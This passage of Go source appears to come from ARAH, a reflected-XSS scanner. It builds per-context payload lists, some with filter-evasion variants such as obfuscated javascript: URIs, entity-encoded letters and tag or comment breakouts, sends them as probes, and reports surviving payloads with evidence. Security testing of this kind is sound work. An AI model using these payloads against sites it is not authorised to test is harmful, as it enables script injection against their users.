				plainCand(`<body onscroll=`+call+`><br><input autofocus>`),
				plainCand(`"><svg onload=`+call+`>"@x.y`),
				// Auto-firing HTML5 vectors (no hover/click required).
				plainCand(`<input autofocus onfocus=`+call+`>`),
				plainCand(`<video><source onerror=`+call+`>`),
				plainCand(`<marquee onstart=`+call+`>`),
				plainCand(`<svg><animate onbegin=`+call+`>`),
			)
		}
		return p
	case "attribute":
		p := []candidate{
			plainCand(`" autofocus onfocus=` + call + ` x="`),
			plainCand(`' autofocus onfocus=` + call + ` x='`),
			plainCand(`"><svg onload=` + call + `>`),
			plainCand(`'><svg onload=` + call + `>`),
		}
		if level == "advanced" {
			p = append(p,
				plainCand(`'><img src=x onerror=`+call+`>`),
				plainCand(`" onmouseover=`+call+` "`),
				entityCand(`&quot;><svg onload=`+call+`>`),
				plainCand(`" autofocus onfocus=alert&#40;'`+token+`'&#41; x="`),
			)
		}
		return p
	case "attribute-url":
		p := []candidate{
			plainCand(`javascript:` + call),
			plainCand(`data:text/html,<script>` + call + `</script>`),
			plainCand(`javascript:` + call + `//`),
		}
		if level == "advanced" {
			p = append(p,
				plainCand("java\tscript:"+call),
				plainCand(`&#106;avascript:`+call),
				plainCand(`java`+"\n"+`script:`+call),
			)
		}
		return p
	case "unquoted":
		p := []candidate{plainCand(`onmouseover=` + call + ` autofocus`)}
		if level == "advanced" {
			p = append(p,
				plainCand(` autofocus onfocus=`+call+` x=`),
				plainCand(`/onmouseover=`+call),
			)
		}
		return p
	case "comment":
		p := []candidate{
			plainCand(`--><svg onload=` + call + `>`),
			plainCand(`--><img src=x onerror=` + call + `>`),
		}
		if level == "advanced" {
			p = append(p,
				entityCand(`--&gt;<svg onload=`+call+`&gt;`),
				rawCand(`--><svg onload=`+call+`>`),
				plainCand(`--><body onscroll=`+call+`>`),
			)
		}
		return p
	case "rcdata":
		p := []candidate{
			plainCand(`</title><svg onload=` + call + `>`),
			plainCand(`</textarea><img src=x onerror=` + call + `>`),
		}
		if level == "advanced" {
			p = append(p, entityCand(`&lt;/title&gt;&lt;svg onload=`+call+`&gt;`))
		}
		return p
	case "script":
		p := []candidate{
			plainCand(`';` + call + `;//`),
			plainCand(`";` + call + `;//`),
			plainCand(`</script><svg onload=` + call + `>`),
		}
		if level == "advanced" {
			p = append(p,
				plainCand(`'+`+call+`+'`),
				plainCand(`${`+call+`}`),
				plainCand(`</script><img src=x onerror=`+call+`>`),
			)
		}
		return p
	case "style":
		p := []candidate{plainCand(`</style><svg onload=` + call + `>`)}
		if level == "advanced" {
			p = append(p, plainCand(`</style><img src=x onerror=`+call+`>`))
		}
		return p
	}
	return nil
}

// runLadder sends each candidate once and reports the first whose value
// survives (after server-side decoding) into the response body.
func runLadder(c *httpx.Client, in Input, ep endpoint, kind, token string, filtered bool, probes *int) (model.Finding, string, bool, int) {
	ladder := payloadLadder(kind, token, in, filtered)
	if len(ladder) == 0 {
		return model.Finding{}, "", false, 0
	}
	for _, cand := range ladder {
		reqURL := candidateURL(ep, cand)
		resp, err := c.Get(reqURL)
		*probes++
		if err != nil || masked(c, resp) {
			continue
		}
		if survives(string(resp.Body), cand) {
			f := payloadFinding(in.Base, reqURL, in.UA, ep.param, kind, cand.label, resp, severityFor(resp), token)
			return f, cand.label, true, len(ladder)
		}
	}
	return model.Finding{}, "", false, len(ladder)
}

func candidateURL(ep endpoint, cand candidate) string {
	if cand.raw {
		return withRawParam(ep.url, ep.param, cand.value)
	}
	return withParam(ep.url, ep.param, cand.value)
}

// survives reports whether the payload reached the browser in an executable
// form. An entity-encoded delimiter (`&lt;img…`) is only executable when the
// server decoded it into real markup — a raw `&lt;` in a text node renders as
// text. Entity-encoded characters *inside* a real tag (labs 17/100) are plain
// candidates: the browser decodes attribute values, so raw reflection suffices.
func survives(body string, cand candidate) bool {
	if cand.fold {
		return strings.Contains(strings.ToLower(body), strings.ToLower(cand.label))
	}
	if cand.enc {
		return strings.Contains(body, html.UnescapeString(cand.label))
	}
	if strings.Contains(body, cand.label) {
		return true
	}
	if !cand.raw {
		if d := html.UnescapeString(cand.label); d != cand.label && strings.Contains(body, d) {
			return true
		}
	}
	return false
}

// entityLetters renders every ASCII letter as a numeric character reference so
// a filter that uppercases input cannot change the payload (lab 100).
func entityLetters(s string) string {
	var b strings.Builder
	for _, r := range s {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') {
			fmt.Fprintf(&b, "&#%d;", r)
		} else {
			b.WriteRune(r)
		}
	}
	return b.String()
}

// breakoutProof closes a comment/RCDATA element with an inert tag and reports
// whether the marker landed in normal HTML.
func breakoutProof(c *httpx.Client, ep endpoint, token, ctx string, probes *int) (bool, *httpx.Response, string, string) {
	marker := "arah" + token
	var payloads []string
	if ctx == "comment" {
		payloads = []string{"--><b id=" + token + ">" + marker + "</b>"}
	} else {
		payloads = []string{
			"</title><b id=" + token + ">" + marker + "</b>",
			"</textarea><b id=" + token + ">" + marker + "</b>",
		}
	}
	for _, p := range payloads {
		reqURL := withParam(ep.url, ep.param, p)
		resp, err := c.Get(reqURL)
		*probes++
		if err != nil || masked(c, resp) {
			continue
		}
		j := strings.Index(string(resp.Body), marker)
		if j < 0 {
			continue
		}
		if k := classify(resp.Body, j); k == "text" || k == "attribute" || k == "unquoted" {
			return true, resp, k, reqURL
		}
	}
	return false, nil, "", ""
}

// fingerprint names the observed filter behaviour for the surface map.
func fingerprint(sent, body, token string) string {
	w := windowAround([]byte(body), token, 120)
	if w == "" {
		w = body
	}
	if strings.Contains(w, strings.ToUpper(token)) {
		return "uppercase transform"
	}
	for _, ent := range []string{"&lt;", "&quot;", "&#39;", "&#x27;", "&amp;"} {
		if strings.Contains(w, ent) {
			return "html-encoded"
		}
	}
	for _, pct := range []string{"%3C", "%3c", "%3E", "%3e", "%22", "%27"} {
		if strings.Contains(w, pct) {
			return "url-encoded"
		}
	}
	if noGT := strings.ReplaceAll(sent, ">", ""); noGT != sent && strings.Contains(body, noGT) {
		return "'>' stripped"
	}
	if noLT := strings.ReplaceAll(sent, "<", ""); noLT != sent && strings.Contains(body, noLT) {
		return "'<' stripped"
	}
	return "filtered"
}

func severityFor(resp *httpx.Response) model.Severity {
	p := strings.TrimSpace(resp.Header.Get("Content-Security-Policy"))
	if p == "" {
		return model.SevHigh
	}
	// A host-allowlist policy ('self' / explicit hosts, no unsafe-inline or
	// unsafe-eval) still blocks an injected inline payload → Medium.
	// A weak policy (unsafe-inline/eval, wildcard, data:) does not mitigate.
	if csp.Mitigates(p) {
		return model.SevMedium
	}
	return model.SevHigh
}

func payloadFinding(base, reqURL, ua, param, kind, payload string, resp *httpx.Response, sev model.Severity, token string) model.Finding {
	return model.Finding{
		ID:       "xss-payload-" + slug(param),
		Title:    "Reflected XSS — context payload accepted (CWE-79)",
		Severity: sev,
		Category: "xss",
		Target:   base,
		URL:      reqURL,
		Evidence: fmt.Sprintf("Request: GET %s\nResponse: HTTP %d · %s\nContext: %s\nPayload: %s\nCSP: %s\n\n...%s...",
			reqURL, resp.Status, resp.Header.Get("Content-Type"), kind, payload, cspOrNone(resp), payloadWindow(resp.Body, payload, token)),
		Repro: fmt.Sprintf("curl -sS -A '%s' '%s' | grep -iF '%s'", ua, reqURL, grepFrag(payload, token)),
		Description: "A context-specific payload survived server-side filtering and was reflected verbatim. " +
			"Server-side reflection is confirmed; browser execution was not verified by ARAH — verify manually or with a " +
			"headless browser. Payload: `" + payload + "`.",
		Source: "arah",
	}
}

// payloadWindow finds evidence even when the payload was case-transformed or
// its letters were numeric entities (the raw token no longer appears).
func payloadWindow(body []byte, payload, token string) string {
	if w := windowAround(body, payload, 160); w != "" {
		return w
	}
	if w := windowAroundFold(body, payload, 160); w != "" {
		return w
	}
	if w := windowAround(body, token, 160); w != "" {
		return w
	}
	return windowAroundFold(body, grepFrag(payload, token), 160)
}

// grepFrag returns a quote-free, case-stable fragment for the repro pipe.
func grepFrag(payload, token string) string {
	frag := payload
	if i := strings.IndexAny(frag, `'"`); i >= 0 {
		frag = frag[:i]
	}
	frag = strings.TrimSpace(frag)
	if len(frag) > 32 {
		frag = frag[:32]
	}
	if frag == "" {
		return token
	}
	return frag
}

func windowAroundFold(body []byte, needle string, n int) string {
	s := string(body)
	i := strings.Index(strings.ToLower(s), strings.ToLower(needle))
	if i < 0 {
		return ""
	}
	start := i - n
	if start < 0 {
		start = 0
	}
	end := i + len(needle) + n
	if end > len(s) {
		end = len(s)
	}
	return strings.TrimSpace(s[start:end])
}

// ---- helpers ----

// indexFold returns the index of needle in s, falling back to an ASCII
// case-insensitive search (an uppercase-transform filter rewrites the canary).
func indexFold(s, needle string) int {
	if i := strings.Index(s, needle); i >= 0 {
		return i
	}
	if needle == "" {
		return -1
	}
	return strings.Index(strings.ToLower(s), strings.ToLower(needle))
}

func newToken() string {
	var b [4]byte
	if _, err := rand.Read(b[:]); err != nil {
		return "arah5eed5eed"
	}
	return "arah" + hex.EncodeToString(b[:])
}

func withParam(rawurl, name, value string) string {
	u, err := url.Parse(rawurl)
	if err != nil {
		return rawurl
	}
	q := u.Query()
	q.Set(name, value)
	u.RawQuery = q.Encode() // percent-encodes quotes/tags → shell-safe
	return u.String()
}

// withRawParam sets name to an already percent-encoded value without re-encoding
// it, keeping the other query parameters intact. Used by double-encoding payloads.
func withRawParam(rawurl, name, rawValue string) string {
	u, err := url.Parse(rawurl)
	if err != nil {
		return rawurl
	}
	q := u.Query()
	q.Del(name)
	enc := q.Encode()
	if enc != "" {
		enc += "&"
	}
	u.RawQuery = enc + url.QueryEscape(name) + "=" + rawValue
	return u.String()
}

func resolve(page, ref string) string {
	pu, err := url.Parse(page)
	if err != nil {
		return ref
	}
	ru, err := url.Parse(ref)
	if err != nil {
		return ref
	}
	return pu.ResolveReference(ru).String()
}

func sameHost(base string, u *url.URL) bool {
	bu, err := url.Parse(base)
	if err != nil {
		return false
	}
	return strings.EqualFold(u.Hostname(), bu.Hostname())
}

func attrValue(re *regexp.Regexp, attrs string) string {
	m := re.FindStringSubmatch(attrs)
	if len(m) > 1 {
		return m[1]
	}
	return ""
}

func isHTML(ct string) bool {
	l := strings.ToLower(ct)
	return strings.Contains(l, "text/html") || strings.Contains(l, "application/xhtml")
}

func masked(c *httpx.Client, resp *httpx.Response) bool {
	sig := waf.Detect(resp.Status, resp.Header, resp.Body)
	if sig.Masked() || resp.Status == 429 || resp.Status == 503 {
		c.SlowDown()
		return true
	}
	return false
}

func assetPath(p string) bool {
	l := strings.ToLower(p)
	if i := strings.LastIndexAny(l, "/?#"); i >= 0 {
		l = l[i+1:]
	}
	i := strings.LastIndex(l, ".")
	if i < 0 {
		return false
	}
	switch l[i:] {
	case ".css", ".js", ".mjs", ".map", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".webp",
		".ico", ".woff", ".woff2", ".ttf", ".eot", ".mp4", ".webm", ".mp3", ".pdf", ".zip":
		return true
	}
	return false
}

func redirectish(name string) bool {
	l := strings.ToLower(strings.TrimSpace(name))
	switch l {
	case "redirect", "redirect_to", "redirect_uri", "redirect_url", "redirecturl", "url", "link",
		"goto", "return", "returnto", "return_to", "returnurl", "return_url", "returnpath",
		"return_path", "next", "continue", "destination", "dest", "target", "redir", "forward",
		"out", "view", "callback", "callback_url", "checkout_url", "success_url", "cancel_url",
		"back", "backurl", "back_url", "to", "ref", "referrer", "image_url", "img_url", "load_url":
		return true
	}
	for _, k := range []string{"redirect", "returnurl", "return_url", "returnto", "return_to",
		"destination", "callback", "success_url", "cancel_url", "goto"} {
		if strings.Contains(l, k) {
			return true
		}
	}
	return false
}

// unsafeParam avoids GET requests that could change server state.
func unsafeParam(name string) bool {
	l := strings.ToLower(strings.TrimSpace(name))
	switch l {
	case "save", "submit", "update", "create", "upload", "import", "edit", "add", "send",
		"pay", "confirm", "reset", "disable", "delete", "remove":
		return true
	}
	for _, k := range []string{"logout", "signout", "delete", "remove", "unlink", "revoke",
		"unsubscribe", "deactivate", "purchase", "checkout", "transfer", "withdraw", "approve", "cancel"} {
		if strings.HasPrefix(l, k) {
			return true
		}
	}
	return false
}

func cspOrNone(resp *httpx.Response) string {
	policy := strings.TrimSpace(resp.Header.Get("Content-Security-Policy"))
	if policy == "" {
		return "(none observed)"
	}
	return policy
}

func cspNote(resp *httpx.Response) string {
	policy := strings.TrimSpace(resp.Header.Get("Content-Security-Policy"))
	if policy == "" {
		return "No Content-Security-Policy was observed on the response."
	}
	short := policy
	if len(short) > 160 {
		short = short[:160] + "…"
	}
	an := csp.Analyze(policy)
	if an.ScriptWeak {
		var problems []string
		for _, i := range an.Issues {
			problems = append(problems, i.Problem)
			if len(problems) == 2 {
				break
			}
		}
		return "CSP present but weak (" + strings.Join(problems, "; ") +
			"); executing an injected payload is likely still possible: " + short
	}
	if an.Strong {
		return "CSP present and restricts inline/eval (execution may be mitigated; verify): " + short
	}
	return "CSP present (may mitigate execution; verify): " + short
}

func windowAround(body []byte, needle string, n int) string {
	s := string(body)
	i := strings.Index(s, needle)
	if i < 0 {
		return ""
	}
	start := i - n
	if start < 0 {
		start = 0
	}
	end := i + len(needle) + n
	if end > len(s) {
		end = len(s)
	}
	return strings.TrimSpace(s[start:end])
}

func slug(s string) string {
	var b strings.Builder
	for _, r := range strings.TrimSpace(s) {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9', r == '-', r == '_':
			b.WriteRune(r)
		default:
			b.WriteByte('-')
		}
	}
	out := strings.Trim(b.String(), "-")
	if out == "" {
		return "param"
	}
	return out
}
